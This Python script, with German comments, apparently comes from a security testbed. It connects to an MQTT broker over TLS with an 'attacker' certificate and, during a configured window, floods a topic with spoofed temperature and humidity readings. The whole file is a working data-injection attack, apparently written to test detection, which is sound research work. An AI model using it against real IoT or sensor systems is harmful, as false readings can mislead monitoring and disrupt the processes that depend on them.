# src/mqtt_attacker.py

import argparse
import json
import time

import yaml
import paho.mqtt.client as mqtt


def load_config(path: str) -> dict:
    with open(path, "r", encoding="utf-8") as f:
        return yaml.safe_load(f)


def main() -> None:
    parser = argparse.ArgumentParser(description="MQTT Angreifer-Publisher (Spoof)")
    parser.add_argument(
        "--config",
        "-c",
        type=str,
        default="configs/mqtt_attack_spoof_001.yaml",
        help="Pfad zur YAML-Konfiguration",
    )
    args = parser.parse_args()

    cfg = load_config(args.config)

    broker_host = cfg["broker_host"]
    broker_port = int(cfg.get("broker_port", 8883))
    topic = cfg["topic"]
    duration_s = float(cfg.get("duration_s", 600.0))

    attack_cfg = cfg["attack"]
    start_s = float(attack_cfg.get("start_s", 60.0))
    end_s = float(attack_cfg.get("end_s", 540.0))
    rate_hz = float(attack_cfg.get("rate_hz", 10.0))
    spoof_T = float(attack_cfg.get("spoof_T", 100.0))
    spoof_RH = float(attack_cfg.get("spoof_RH", 150.0))

    tls_cfg = cfg.get("tls", {})
    ca_path = tls_cfg["ca"]
    cert_path = tls_cfg["cert"]   # -> hier attacker.crt
    key_path = tls_cfg["key"]     # -> hier attacker.key

    print(f"[ATTACKER] Verbinde zu {broker_host}:{broker_port} (TLS)...")

    client = mqtt.Client(
        client_id="mqtt-env-attacker",
        protocol=mqtt.MQTTv311,
    )

    client.tls_set(
        ca_certs=ca_path,
        certfile=cert_path,
        keyfile=key_path,
    )

    client.connect(broker_host, broker_port, keepalive=60)
    client.loop_start()

    t0 = time.time()
    end_time = t0 + duration_s
    seq = 0

    print(f"[ATTACKER] Starte Spoof-Phase von {start_s}s bis {end_s}s")

    try:
        while time.time() < end_time:
            now_rel = time.time() - t0

            # Nur in der Angriffsspanne senden
            if start_s <= now_rel <= end_s:
                payload = {
                    "ts_src": time.time(),
                    "seq": seq,
                    "T": spoof_T,
                    "RH": spoof_RH,
                    "src": "attacker",
                }
                client.publish(topic, json.dumps(payload), qos=1)
                seq += 1

                time.sleep(1.0 / rate_hz)
            else:
                # Außerhalb der Angriffsspanne nichts senden
                time.sleep(0.1)
    finally:
        client.loop_stop()
        client.disconnect()

    print(f"[ATTACKER] Fertig, gesendete Spoof-Nachrichten: {seq}")


if __name__ == "__main__":
    main()
